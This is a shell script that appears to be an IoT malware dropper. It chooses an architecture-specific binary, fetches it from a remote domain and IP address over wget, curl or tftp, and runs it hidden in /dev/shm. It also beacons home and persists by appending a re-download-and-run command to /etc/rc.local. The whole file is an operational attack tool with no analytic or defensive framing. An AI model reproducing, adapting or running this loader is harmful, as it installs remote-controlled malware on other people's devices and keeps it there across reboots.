#!/bin/sh
URL_BASE="http://snowgirl.zki.lol"
TFTP_HOST="5.161.217.124"

ARCH=$(uname -m)
case "$ARCH" in
    mips|mips64)             BIN="m12-agent-mips" ;;
    mipsel|mips64el)         BIN="m12-agent-mipsel" ;;
    armv5tel|armv6l|armv7l|armv8l) BIN="vshell.arm" ;;
    aarch64)                 BIN="vshell.arm64" ;;
    i386|i486|i586|i686)     BIN="vshell.i386" ;;
    x86_64)                  BIN="vshell.x86_64" ;;
    *)                       exit 0 ;;
esac

if touch /dev/shm/.wtest 2>/dev/null; then
    rm -f /dev/shm/.wtest
    DIR="/dev/shm"
else
    DIR="/tmp/var"
    mkdir -p "$DIR" 2>/dev/null
fi

fetch_gz() {
    _bin="$1"; _dst="$2"
    wget -qO /tmp/m12.gz "${URL_BASE}/${_bin}.gz" 2>/dev/null \
    || busybox wget -qO /tmp/m12.gz "${URL_BASE}/${_bin}.gz" 2>/dev/null \
    || curl -s -o /tmp/m12.gz "${URL_BASE}/${_bin}.gz" 2>/dev/null \
    || tftp -g -r "${_bin}.gz" "$TFTP_HOST" -l /tmp/m12.gz 2>/dev/null \
    || return 1
    [ -s /tmp/m12.gz ] || return 1
    gunzip -c /tmp/m12.gz > "$_dst" 2>/dev/null
    rm -f /tmp/m12.gz
    [ -s "$_dst" ]
}

wget -qO- "${URL_BASE}/hi?alive=&arch=${ARCH}" >/dev/null 2>&1
busybox wget -qO- "${URL_BASE}/hi?alive=&arch=${ARCH}" >/dev/null 2>&1

fetch_gz "$BIN" "$DIR/.m12" || exit 1
chmod +x "$DIR/.m12" 2>/dev/null

# double-fork detach - no nohup needed, survives parent exit cleanly
if [ -f "$DIR/.m12" ]; then
    ("$DIR/.m12" >/dev/null 2>&1 </dev/null &)
fi

PERSIST_CMD="( sleep 20; tftp -g -r canary.sh $TFTP_HOST -l /tmp/var/canary.sh 2>/dev/null; sh /tmp/var/canary.sh ) &"
if [ -w /etc/rc.local ]; then
    grep -q "canary" /etc/rc.local 2>/dev/null || echo "$PERSIST_CMD" >> /etc/rc.local
fi
